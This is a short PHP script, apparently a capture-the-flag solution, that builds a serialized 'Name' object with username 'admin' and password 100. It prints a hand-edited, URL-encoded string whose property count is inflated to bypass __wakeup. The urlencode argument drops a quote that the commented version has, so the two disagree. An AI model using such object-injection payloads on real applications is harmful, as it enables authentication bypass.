<?php
    class Name{
        private $username = 'nonono';
        private $password = 'yesyes';
    
        public function __construct($username,$password){
            $this->username = $username;
            $this->password = $password;
        }
    }


    $a = new Name('admin', 100);
    // $a->username = "admin";
    // $a->password = 100;
    echo serialize($a);
    // O:4:"Name":3:{s:14:"%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}
    echo urlencode('O:4:"Name":3:{s:14:%00Name%00username";s:5:"admin";s:14:"%00Name%00password";i:100;}');
?>